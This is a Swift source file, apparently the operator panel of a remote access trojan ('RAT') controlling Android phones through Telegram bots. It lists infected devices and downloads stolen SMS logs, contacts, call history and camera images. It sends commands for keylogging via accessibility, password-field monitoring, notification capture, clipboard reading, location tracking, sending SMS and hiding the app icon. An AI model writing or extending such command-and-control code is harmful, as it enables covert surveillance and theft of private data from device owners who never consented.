// Sources/RAT/CihazlarView.swift
// Değişiklik: "Erişilebilirlik" grubu eklendi, eksik komutlar eklendi (/bildirim_ac, /bildirim_kapat, /bildirimler,
// /ekran_gecmisi, /klavye, /pano_gecmisi, /tarama, /tarama_kapat, /tarama_son, /erisim_durum, /erisim, /sifre_durum,
// /anlik, /kaldir). "Kontrol" grubu korundu. Silme yok.

import SwiftUI
import QuickLook

struct CihazlarView: View {
    @Environment(CihazStore.self) private var store
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex
    @State private var arama = ""
    @State private var seciliCihaz: Cihaz? = nil
    @State private var seciliMod = false
    @State private var seciliIDler: Set<Int64> = []
    @State private var onaySil: Int64? = nil
    @State private var onayToplu = false

    var body: some View {
        let accent = Color(hex: accentHex)
        NavigationStack {
            ScrollView {
                VStack(spacing: 10) {
                    if let hata = store.sonHata {
                        Text(hata)
                            .font(.caption)
                            .foregroundColor(.red)
                            .padding(8)
                            .frame(maxWidth: .infinity, alignment: .leading)
                            .background(Color.red.opacity(0.12))
                            .clipShape(RoundedRectangle(cornerRadius: 8))
                    }

                    let liste = filtreliListe
                    if liste.isEmpty {
                        VStack(spacing: 8) {
                            Image(systemName: "antenna.radiowaves.left.and.right")
                                .font(.largeTitle)
                                .foregroundColor(accent.opacity(0.7))
                            Text("Henüz cihaz mesajı yok")
                                .font(.subheadline.weight(.semibold))
                                .foregroundColor(.white.opacity(0.9))
                            Text("Gruptaki cihaz botlarından gelen mesajlar burada listelenir.")
                                .font(.caption)
                                .foregroundColor(.white.opacity(0.6))
                                .multilineTextAlignment(.center)
                        }
                        .padding(24)
                        .frame(maxWidth: .infinity)
                        .background(Color.white.opacity(0.06))
                        .clipShape(RoundedRectangle(cornerRadius: 12))
                    } else {
                        ForEach(liste, id: \.botUserId) { cihaz in
                            if seciliMod {
                                Button {
                                    toggleSecim(cihaz.botUserId)
                                } label: {
                                    HStack(spacing: 8) {
                                        Image(systemName: seciliIDler.contains(cihaz.botUserId) ? "checkmark.circle.fill" : "circle")
                                            .foregroundColor(accent)
                                        CihazSatiri(cihaz: cihaz, accent: accent)
                                    }
                                }
                                .buttonStyle(.plain)
                            } else {
                                Button {
                                    seciliCihaz = cihaz
                                } label: {
                                    CihazSatiri(cihaz: cihaz, accent: accent)
                                }
                                .buttonStyle(.plain)
                                .contextMenu {
                                    Button(role: .destructive) {
                                        store.cihazSil(cihaz.botUserId)
                                    } label: {
                                        Label("Cihazı Sil", systemImage: "trash")
                                    }
                                    Button {
                                        seciliMod = true
                                        seciliIDler = [cihaz.botUserId]
                                    } label: {
                                        Label("Toplu Sil", systemImage: "checkmark.circle")
                                    }
                                }
                            }
                        }
                    }
                }
                .padding(12)
            }
            .navigationTitle(seciliMod ? "Seçili: \(seciliIDler.count)" : "Cihazlar")
            .navigationBarTitleDisplayMode(.inline)
            .searchable(text: $arama, prompt: "Model / @bot ara")
            .toolbar {
                ToolbarItem(placement: .topBarLeading) {
                    if seciliMod {
                        Button("İptal") {
                            seciliMod = false
                            seciliIDler.removeAll()
                        }
                        .foregroundColor(.white)
                    } else {
                        HStack(spacing: 6) {
                            Circle()
                                .fill(store.pollAktif ? Color.green : Color.orange)
                                .frame(width: 8, height: 8)
                            Text(store.pollAktif ? "Canlı" : "Bekliyor")
                                .font(.caption2)
                                .foregroundColor(.white.opacity(0.7))
                        }
                    }
                }
                ToolbarItem(placement: .topBarTrailing) {
                    if seciliMod {
                        Button(role: .destructive) {
                            onayToplu = true
                        } label: {
                            Text("Sil (\(seciliIDler.count))")
                                .foregroundColor(.red)
                        }
                        .disabled(seciliIDler.isEmpty)
                    } else {
                        Text("\(store.cihazlar.count) cihaz")
                            .font(.caption2)
                            .foregroundColor(.white.opacity(0.7))
                    }
                }
            }
            .navigationDestination(item: $seciliCihaz) { cihaz in
                CihazDetayView(cihaz: cihaz)
            }
            .confirmationDialog("Toplu silinsin mi?", isPresented: $onayToplu, titleVisibility: .visible) {
                Button("\(seciliIDler.count) cihazı sil", role: .destructive) {
                    store.topluSil(Array(seciliIDler))
                    seciliIDler.removeAll()
                    seciliMod = false
                }
                Button("İptal", role: .cancel) {}
            }
        }
        .preferredColorScheme(.dark)
    }

    private func toggleSecim(_ id: Int64) {
        if seciliIDler.contains(id) { seciliIDler.remove(id) } else { seciliIDler.insert(id) }
    }

    private var filtreliListe: [Cihaz] {
        let tumu = store.siralanmis()
        let q = arama.trimmingCharacters(in: .whitespaces).lowercased()
        if q.isEmpty { return tumu }
        return tumu.filter {
            $0.model.lowercased().contains(q) ||
            $0.botUsername.lowercased().contains(q) ||
            ($0.androidId?.lowercased().contains(q) ?? false)
        }
    }
}

private struct CihazSatiri: View {
    let cihaz: Cihaz
    let accent: Color

    var body: some View {
        HStack(spacing: 12) {
            ZStack {
                Circle()
                    .fill(LinearGradient(colors: [accent.opacity(0.9), accent.opacity(0.5)], startPoint: .topLeading, endPoint: .bottomTrailing))
                    .frame(width: 42, height: 42)
                Image(systemName: "iphone.gen3")
                    .font(.system(size: 18, weight: .semibold))
                    .foregroundColor(.white)
            }
            VStack(alignment: .leading, spacing: 3) {
                HStack(spacing: 6) {
                    Text(cihaz.baslik)
                        .font(.subheadline.weight(.bold))
                        .foregroundColor(.white)
                        .lineLimit(1)
                    if !cihaz.uyarilar.isEmpty {
                        Image(systemName: "exclamationmark.triangle.fill")
                            .font(.caption2)
                            .foregroundColor(.yellow)
                    }
                }
                Text(cihaz.altBaslik)
                    .font(.caption2)
                    .foregroundColor(accent.opacity(0.95))
                    .lineLimit(1)
                Text(cihaz.sonMesaj.isEmpty ? "—" : cihaz.sonMesaj)
                    .font(.caption2)
                    .foregroundColor(.white.opacity(0.65))
                    .lineLimit(1)
            }
            Spacer()
            VStack(alignment: .trailing, spacing: 2) {
                Text(kisaZaman(cihaz.sonGorulme))
                    .font(.caption2)
                    .foregroundColor(.white.opacity(0.5))
                Text("\(cihaz.mesajlar.count)")
                    .font(.caption2.weight(.bold))
                    .foregroundColor(.white.opacity(0.8))
                    .padding(.horizontal, 6)
                    .padding(.vertical, 1)
                    .background(Color.white.opacity(0.12))
                    .clipShape(Capsule())
            }
        }
        .padding(10)
        .background(Color.white.opacity(0.06))
        .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
        .overlay(
            RoundedRectangle(cornerRadius: 12, style: .continuous)
                .stroke(Color.white.opacity(0.08), lineWidth: 1)
        )
    }

    private func kisaZaman(_ d: Date) -> String {
        let f = RelativeDateTimeFormatter()
        f.locale = Locale(identifier: "tr_TR")
        f.unitsStyle = .abbreviated
        return f.localizedString(for: d, relativeTo: Date())
    }
}

// MARK: - Detay

struct CihazDetayView: View {
    @Bindable var cihaz: Cihaz
    @AppStorage("accentHex") private var accentHex = Theme.defaultHex
    @State private var sekme: Sekme = .akis
    @State private var komutGonderiliyor: String? = nil
    @State private var komutHata: String? = nil
    @State private var onizlemeURL: URL? = nil
    @State private var onizlemeHata: String? = nil
    @State private var dosyaYukleniyorID: String? = nil
    @State private var metinOnbellek: [String: String] = [:]

    enum Sekme: String, CaseIterable, Identifiable {
        case akis = "Akış"
        case bilgi = "Bilgi"
        case dosyalar = "Dosyalar"
        case komut = "Komut"
        var id: String { rawValue }
    }

    var body: some View {
        let accent = Color(hex: accentHex)
        VStack(spacing: 0) {
            ustBilgi(accent: accent)
            Picker("Sekme", selection: $sekme) {
                ForEach(Sekme.allCases) { s in
                    Text(s.rawValue).tag(s)
                }
            }
            .pickerStyle(.segmented)
            .padding(.horizontal, 12)
            .padding(.bottom, 8)

            switch sekme {
            case .akis: akisGorunumu(accent: accent)
            case .bilgi: bilgiGorunumu(accent: accent)
            case .dosyalar: dosyalarGorunumu(accent: accent)
            case .komut: komutGorunumu(accent: accent)
            }
        }
        .background(Color.black.ignoresSafeArea())
        .navigationTitle(cihaz.baslik)
        .navigationBarTitleDisplayMode(.inline)
        .sheet(item: Binding(
            get: { onizlemeURL.map { OnizlemeItem(url: $0) } },
            set: { onizlemeURL = $0?.url }
        )) { item in
            QLPreviewSarmal(url: item.url)
        }
        .task(id: cihaz.mesajlar.count) {
            await onbellegeAl()
        }
    }

    private func onbellegeAl() async {
        let dosyalar: [(String, String)] = cihaz.mesajlar.compactMap { m in
            if case .document(let fid, let name, _) = m.payload {
                if name.lowercased().hasSuffix(".txt") { return (fid, name) }
            }
            return nil
        }
        for (fid, name) in dosyalar {
            if metinOnbellek[fid] != nil { continue }
            do {
                let url = try await TelegramDosya.indir(fileID: fid, dosyaAdi: name)
                if let icerik = try? String(contentsOf: url, encoding: .utf8) {
                    await MainActor.run { metinOnbellek[fid] = icerik }
                }
            } catch { }
        }
    }

    private func ustBilgi(accent: Color) -> some View {
        VStack(alignment: .leading, spacing: 4) {
            HStack {
                Text(cihaz.altBaslik)
                    .font(.caption.weight(.bold))
                    .foregroundColor(accent)
                Spacer()
                Text("ID: \(cihaz.botUserId)")
                    .font(.caption2.monospaced())
                    .foregroundColor(.white.opacity(0.55))
            }
            if let aid = cihaz.androidId {
                Text("Android ID: \(aid)")
                    .font(.caption2.monospaced())
                    .foregroundColor(.white.opacity(0.55))
                    .lineLimit(1)
            }
            ForEach(cihaz.uyarilar, id: \.self) { u in
                Text(u)
                    .font(.caption2)
                    .foregroundColor(.yellow)
            }
        }
        .padding(.horizontal, 12)
        .padding(.vertical, 8)
        .frame(maxWidth: .infinity, alignment: .leading)
        .background(Color.white.opacity(0.04))
    }

    private func akisGorunumu(accent: Color) -> some View {
        ScrollViewReader { proxy in
            ScrollView {
                LazyVStack(alignment: .leading, spacing: 8) {
                    ForEach(cihaz.mesajlar) { m in
                        MesajBalonu(
                            mesaj: m,
                            accent: accent,
                            metin: metinOnbellek[fileID(of: m) ?? ""]
                        )
                        .id(m.id)
                    }
                    Color.clear.frame(height: 1).id("dip")
                }
                .padding(12)
            }
            .onChange(of: cihaz.mesajlar.count) { _, _ in
                withAnimation(.easeOut(duration: 0.2)) {
                    proxy.scrollTo("dip", anchor: .bottom)
                }
            }
        }
    }

    private func fileID(of m: CihazMesaji) -> String? {
        if case .document(let fid, _, _) = m.payload { return fid }
        return nil
    }

    private func bilgiGorunumu(accent: Color) -> some View {
        ScrollView {
            VStack(spacing: 10) {
                izinKarti(accent: accent)
                BilgiKapsamiCard(accent: accent)
                if let aid = cihaz.androidId {
                    HStack {
                        Text("Bu cihaz Android ID:")
                            .font(.caption)
                            .foregroundColor(.white.opacity(0.6))
                        Text(aid)
                            .font(.caption.monospaced())
                            .foregroundColor(.white.opacity(0.85))
                        Spacer()
                    }
                    .padding(10)
                    .background(Color.white.opacity(0.06))
                    .clipShape(RoundedRectangle(cornerRadius: 10))
                }
            }
            .padding(12)
        }
    }

    private struct IzinSatiri: Identifiable {
        let id = UUID()
        let ad: String
        let durum: Durum
        enum Durum { case verildi, verilmedi, bilinmiyor }
        var metin: String {
            switch durum {
            case .verildi: return "İZİN VERİLDİ"
            case .verilmedi, .bilinmiyor: return "İZİN VERİLMEDİ"
            }
        }
        var renk: Color {
            switch durum {
            case .verildi: return .green
            case .verilmedi, .bilinmiyor: return .red
            }
        }
    }

    private func izinDurumlari() -> [IzinSatiri] {
        let metinler = cihaz.mesajlar.compactMap { m -> String? in
            switch m.payload {
            case .text(let t): return t
            case .document(_, let n, _): return n + " " + (m.rawCaption ?? "")
            }
        }.joined(separator: "\n").lowercased()

        func reddedildi(_ anahtar: [String]) -> Bool { anahtar.contains { metinler.contains($0) } }
        func kabul(_ anahtar: [String]) -> Bool { anahtar.contains { metinler.contains($0) } }
        func durum(ad: String, red: [String], kabulK: [String]) -> IzinSatiri {
            if reddedildi(red) { return IzinSatiri(ad: ad, durum: .verilmedi) }
            if kabul(kabulK) { return IzinSatiri(ad: ad, durum: .verildi) }
            return IzinSatiri(ad: ad, durum: .bilinmiyor)
        }

        return [
            durum(ad: "SMS", red: ["smsonaylanmadı", "❌ sms izni"], kabulK: ["sms_kayitlari.txt", "sms gönderildi"]),
            durum(ad: "Kişiler", red: ["kişiler izni onaylanmadı", "❌ kişiler izni"], kabulK: ["kisiler.txt"]),
            durum(ad: "Arama Geçmişi", red: ["arama geçmişi izni onaylanmadı", "❌ arama geçmişi izni"], kabulK: ["arama_gecmisi.txt"]),
            durum(ad: "Anlık SMS", red: ["anlık sms izni onaylanmadı", "❌ anlık sms izni"], kabulK: ["yeni sms"]),
            durum(ad: "Kamera", red: ["kamera izni onaylanmadı", "❌ kamera izni"], kabulK: ["kamera", "cam_back.jpg", "cam_front.jpg"]),
            durum(ad: "Konum", red: ["konum izni verilmemiş"], kabulK: ["konum bilgisi", "google maps"]),
            durum(ad: "Galeri", red: ["fotoğraf izni yok"], kabulK: ["fotoğraf gönderimi tamamlandı", "foto_"]),
            durum(ad: "Tüm Dosyalar", red: ["erişim yok", "tüm dosyalara erişim izni gerekli"], kabulK: ["📂 /storage/emulated/0", "cihaz_sistem.txt"])
        ]
    }

    private func izinKarti(accent: Color) -> some View {
        VStack(alignment: .leading, spacing: 6) {
            Text("İzin Durumu")
                .font(.subheadline.weight(.bold))
                .foregroundColor(.white)
            Text("Cihazın gönderdiği raporlara göre. Rapor yoksa /bilgi gönder.")
                .font(.caption2)
                .foregroundColor(.white.opacity(0.55))
            ForEach(izinDurumlari()) { izin in
                HStack {
                    Text(izin.ad)
                        .font(.caption.weight(.semibold))
                        .foregroundColor(.white.opacity(0.9))
                    Spacer()
                    Text(izin.metin)
                        .font(.caption2.weight(.bold))
                        .foregroundColor(izin.renk)
                        .padding(.horizontal, 6)
                        .padding(.vertical, 2)
                        .background(izin.renk.opacity(0.15))
                        .clipShape(Capsule())
                }
                .padding(.vertical, 2)
            }
        }
        .padding(12)
        .frame(maxWidth: .infinity, alignment: .leading)
        .background(Color.white.opacity(0.06))
        .clipShape(RoundedRectangle(cornerRadius: 12, style: .continuous))
    }

    private func dosyalarGorunumu(accent: Color) -> some View {
        let dosyalar: [(CihazMesaji, String, String?)] = cihaz.mesajlar.compactMap { m -> (CihazMesaji, String, String?)? in
            if case .document(let fid, let name, _) = m.payload {
                return (m, fid, name)
            }
            return nil
        }
        return ScrollView {
            VStack(alignment: .leading, spacing: 10) {
                if let onizlemeHata {
                    Text(onizlemeHata).font(.caption).foregroundColor(.red)
                }
                if dosyalar.isEmpty {
                    Text("Henüz dosya yok. /yenile2 veya /sms, /wifi, /kisiler komutu gönder.")
                        .font(.caption)
                        .foregroundColor(.white.opacity(0.6))
                        .padding(.top, 12)
                } else {
                    ForEach(dosyalar, id: \.0.id) { (mesaj, fileID, ad) in
                        Button {
                            Task { await dosyaAc(fileID: fileID, ad: ad ?? "dosya", id: mesaj.id) }
                        } label: {
                            HStack(spacing: 10) {
                                Image(systemName: (ad?.lowercased().hasSuffix(".jpg") ?? false) ? "photo" : "doc.text")
                                    .foregroundColor(accent)
                                    .frame(width: 22)
                                VStack(alignment: .leading, spacing: 2) {
                                    Text(ad ?? "dosya")
                                        .font(.caption.monospaced())
                                        .foregroundColor(.white.opacity(0.9))
                                        .lineLimit(1)
                                    if let cap = mesaj.rawCaption, !cap.isEmpty {
                                        Text(cap)
                                            .font(.caption2)
                                            .foregroundColor(.white.opacity(0.55))
                                            .lineLimit(1)
                                    }
                                }
                                Spacer()
                                if dosyaYukleniyorID == mesaj.id {
                                    ProgressView().scaleEffect(0.7)
                                } else {
                                    Image(systemName: "eye")
                                        .foregroundColor(.white.opacity(0.6))
                                }
                            }
                            .padding(10)
                            .background(Color.white.opacity(0.06))
                            .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
                        }
                        .buttonStyle(.plain)
                        .disabled(dosyaYukleniyorID != nil)
                    }
                }
            }
            .padding(12)
        }
    }

    private func dosyaAc(fileID: String, ad: String, id: String) async {
        dosyaYukleniyorID = id
        onizlemeHata = nil
        defer { dosyaYukleniyorID = nil }
        do {
            let url = try await TelegramDosya.indir(fileID: fileID, dosyaAdi: ad)
            onizlemeURL = url
        } catch {
            onizlemeHata = "Dosya açılamadı: \(error.localizedDescription)"
        }
    }

    private func komutGorunumu(accent: Color) -> some View {
        ScrollView {
            VStack(alignment: .leading, spacing: 10) {
                Text("Komutlar gruba \(cihaz.altBaslik) mention'ı ile gönderilir.")
                    .font(.caption2)
                    .foregroundColor(.white.opacity(0.6))

                if let hata = komutHata {
                    Text(hata).font(.caption).foregroundColor(.red)
                }

                let gruplar: [(String, [(String, String)])] = [
                    ("Sistem & Bilgi", [
                        ("/bilgi", "Komut listesi"),
                        ("/yenile", "Anlık durum"),
                        ("/yenile2", "Detaylı rapor"),
                        ("/guvenlik", "Güvenlik taraması"),
                        ("/wifi", "Wi-Fi/ağ/modem"),
                        ("/uygulamalar", "Uygulamalar"),
                        ("/konum", "Konum + adres"),
                        ("/anlik", "Anlık ekran dökümü")
                    ]),
                    ("Medya & İçerik", [
                        ("/kamera", "Arka + ön kamera"),
                        ("/sms", "Son 200 SMS"),
                        ("/sms_yenile", "Son 5 SMS"),
                        ("/sms_gonder", "SMS gönder"),
                        ("/kisiler", "Kişiler"),
                        ("/arama", "Arama geçmişi"),
                        ("/aramalar", "Son 25 arama"),
                        ("/pano", "Panoyu oku"),
                        ("/fotolar 10", "Son 10 fotoğraf")
                    ]),
                    ("Dosya & Uygulama", [
                        ("/dosya", "Kök dizin"),
                        ("/dosya Download", "Klasör listele"),
                        ("/indir", "Dosya indir"),
                        ("/apk_al com.hukumdar.app", "APK çek")
                    ]),
                    ("Kontrol", [
                        ("/fener", "Fener aç"),
                        ("/fener_kapat", "Fener kapat"),
                        ("/simge_gizle", "Simgeyi gizle"),
                        ("/simge_goster", "Simgeyi göster"),
                        ("/kaldir", "Kaldırma kilidini aç")
                    ]),
                    ("Erişilebilirlik", [
                        ("/erisim", "Erişilebilirlik izni rehberi"),
                        ("/erisim_durum", "Servis durumu"),
                        ("/erisim_durumu", "Servis durumu (alias)"),
                        ("/anlik", "Anlık ekran dökümü"),
                        ("/klavye", "Son 30 tuş kaydı"),
                        ("/ekran_gecmisi", "Pencere geçmişi (.txt)"),
                        ("/pano_gecmisi", "Son 20 pano kaydı"),
                        ("/sifre_durum", "Şifre alanı durumu")
                    ]),
                    ("Bildirim & Günlük", [
                        ("/bildirim_ac", "Bildirim yakalamayı aç"),
                        ("/bildirim_kapat", "Bildirim yakalamayı kapat"),
                        ("/bildirimler", "Son 50 bildirim"),
                        ("/ekran_gecmisi", "Pencere geçmişi (.txt)"),
                        ("/klavye", "Son 30 tuş kaydı"),
                        ("/pano_gecmisi", "Son 20 pano kaydı")
                    ]),
                    ("Tarama & Teşhis", [
                        ("/tarama", "Regex taramayı aç"),
                        ("/tarama_kapat", "Regex taramayı kapat"),
                        ("/tarama_son", "Bulunanlar"),
                        ("/erisim_durum", "Erişilebilirlik servis durumu"),
                        ("/erisim", "Erişilebilirlik izni rehberi")
                    ])
                ]

                ForEach(gruplar, id: \.0) { grup in
                    VStack(alignment: .leading, spacing: 6) {
                        Text(grup.0)
                            .font(.caption.weight(.bold))
                            .foregroundColor(accent)
                        ForEach(grup.1, id: \.0) { (cmd, aciklama) in
                            Button {
                                Task { await gonderKomut(cmd) }
                            } label: {
                                HStack {
                                    Text(cmd)
                                        .font(.caption.monospaced())
                                        .foregroundColor(.white)
                                    Spacer()
                                    Text(aciklama)
                                        .font(.caption2)
                                        .foregroundColor(.white.opacity(0.55))
                                    if komutGonderiliyor == cmd {
                                        ProgressView().scaleEffect(0.7)
                                    }
                                }
                                .padding(.vertical, 8)
                                .padding(.horizontal, 10)
                                .background(Color.white.opacity(0.07))
                                .clipShape(RoundedRectangle(cornerRadius: 8))
                            }
                            .buttonStyle(.plain)
                            .disabled(komutGonderiliyor != nil)
                        }
                    }
                    .padding(.bottom, 4)
                }
            }
            .padding(12)
        }
    }

    private func gonderKomut(_ komut: String) async {
        komutGonderiliyor = komut
        komutHata = nil
        defer { komutGonderiliyor = nil }

        let parcalar = komut.split(separator: " ", maxSplits: 1, omittingEmptySubsequences: true)
        guard let ilk = parcalar.first else { return }
        let kalan = parcalar.count > 1 ? " " + parcalar[1] : ""
        let mention = "@\(cihaz.altBaslik.replacingOccurrences(of: "@", with: ""))"
        let tamKomut = "\(ilk)\(mention)\(kalan)"

        let ok = await PollingServisi.komutGonder(metin: tamKomut)
        if !ok { komutHata = "Komut gönderilemedi." }
    }
}

// MARK: - Mesaj balonu

private struct MesajBalonu: View {
    let mesaj: CihazMesaji
    let accent: Color
    var metin: String? = nil
    @State private var paylas = false
    @State private var indirilenURL: URL? = nil
    @State private var yukleniyor = false
    @State private var hata: String? = nil
    @State private var acik = false

    var body: some View {
        VStack(alignment: .leading, spacing: 4) {
            HStack(spacing: 6) {
                Text(mesaj.gonderenKullanici)
                    .font(.caption2.weight(.bold))
                    .foregroundColor(accent)
                Spacer()
                Text(saat(mesaj.tarih))
                    .font(.caption2.monospaced())
                    .foregroundColor(.white.opacity(0.45))
            }
            switch mesaj.payload {
            case .text(let t):
                Text(t)
                    .font(.caption)
                    .foregroundColor(.white.opacity(0.95))
                    .textSelection(.enabled)
            case .document(let fileID, let fileName, let mime):
                VStack(alignment: .leading, spacing: 4) {
                    HStack(spacing: 6) {
                        Image(systemName: mime?.hasPrefix("image/") == true ? "photo" : "doc")
                            .font(.caption)
                            .foregroundColor(accent)
                        Text(fileName)
                            .font(.caption.monospaced())
                            .foregroundColor(.white.opacity(0.9))
                            .lineLimit(1)
                    }
                    if let metin, !metin.isEmpty {
                        Text(acik ? metin : String(metin.prefix(800)))
                            .font(.caption2.monospaced())
                            .foregroundColor(.white.opacity(0.85))
                            .textSelection(.enabled)
                        if metin.count > 800 {
                            Button(acik ? "Küçült" : "Tümünü göster (\(metin.count) kr)") {
                                acik.toggle()
                            }
                            .font(.caption2.weight(.semibold))
                            .foregroundColor(accent)
                        }
                    } else {
                        if let raw = mesaj.rawCaption, !raw.isEmpty {
                            Text(raw)
                                .font(.caption2)
                                .foregroundColor(.white.opacity(0.6))
                                .lineLimit(3)
                        }
                        Button {
                            Task { await dosyaIndir(fileID: fileID, fileName: fileName) }
                        } label: {
                            HStack(spacing: 6) {
                                if yukleniyor { ProgressView().scaleEffect(0.6) }
                                else { Image(systemName: "arrow.down.circle") }
                                Text(yukleniyor ? "İndiriliyor..." : "Dosyayı al (lazy getFile)")
                                    .font(.caption2.weight(.semibold))
                            }
                            .padding(.horizontal, 8)
                            .padding(.vertical, 5)
                            .background(Color.white.opacity(0.08))
                            .clipShape(RoundedRectangle(cornerRadius: 6))
                        }
                        .buttonStyle(.plain)
                    }
                    if let hata { Text(hata).font(.caption2).foregroundColor(.red) }
                }
            }
        }
        .padding(10)
        .frame(maxWidth: .infinity, alignment: .leading)
        .background(Color.white.opacity(0.06))
        .clipShape(RoundedRectangle(cornerRadius: 10, style: .continuous))
        .sheet(isPresented: $paylas) {
            if let u = indirilenURL { ShareSheet(items: [u]) }
        }
    }

    private func saat(_ d: Date) -> String {
        let f = DateFormatter()
        f.dateFormat = "HH:mm"
        return f.string(from: d)
    }

    private func dosyaIndir(fileID: String, fileName: String) async {
        yukleniyor = true
        hata = nil
        defer { yukleniyor = false }
        do {
            let url = try await TelegramDosya.indir(fileID: fileID, dosyaAdi: fileName)
            indirilenURL = url
            paylas = true
        } catch {
            hata = "Dosya: \(error.localizedDescription)"
        }
    }
}

// MARK: - QLPreview

private struct OnizlemeItem: Identifiable {
    let url: URL
    var id: String { url.absoluteString }
}

struct QLPreviewSarmal: UIViewControllerRepresentable {
    let url: URL
    func makeUIViewController(context: Context) -> QLPreviewController {
        let vc = QLPreviewController()
        vc.dataSource = context.coordinator
        return vc
    }
    func updateUIViewController(_ uiViewController: QLPreviewController, context: Context) {
        context.coordinator.url = url
        uiViewController.reloadData()
    }
    func makeCoordinator() -> Coordinator { Coordinator(url: url) }

    final class Coordinator: NSObject, QLPreviewControllerDataSource {
        var url: URL
        init(url: URL) { self.url = url }
        func numberOfPreviewItems(in controller: QLPreviewController) -> Int { 1 }
        func previewController(_ controller: QLPreviewController, previewItemAt index: Int) -> QLPreviewItem {
            url as NSURL
        }
    }
}

// MARK: - Telegram dosya indirme

enum TelegramDosya {
    private static let token = "REPLACE_WITH_SECRET"

    struct GetFileResp: Decodable {
        let ok: Bool
        let result: Result?
        struct Result: Decodable { let file_path: String? }
    }

    static func indir(fileID: String, dosyaAdi: String) async throws -> URL {
        var comps = URLComponents(string: "https://api.telegram.org/bot\(token)/getFile")!
        comps.queryItems = [URLQueryItem(name: "file_id", value: fileID)]
        let (data, _) = try await URLSession.shared.data(from: comps.url!)
        let resp = try JSONDecoder().decode(GetFileResp.self, from: data)
        guard resp.ok, let path = resp.result?.file_path else {
            throw NSError(domain: "TG", code: 1, userInfo: [NSLocalizedDescriptionKey: "getFile başarısız"])
        }
        let fileURL = URL(string: "https://api.telegram.org/file/bot\(token)/\(path)")!
        let (fileData, _) = try await URLSession.shared.data(from: fileURL)
        let dst = FileManager.default.temporaryDirectory.appendingPathComponent(dosyaAdi)
        try? FileManager.default.removeItem(at: dst)
        try fileData.write(to: dst)
        return dst
    }
}
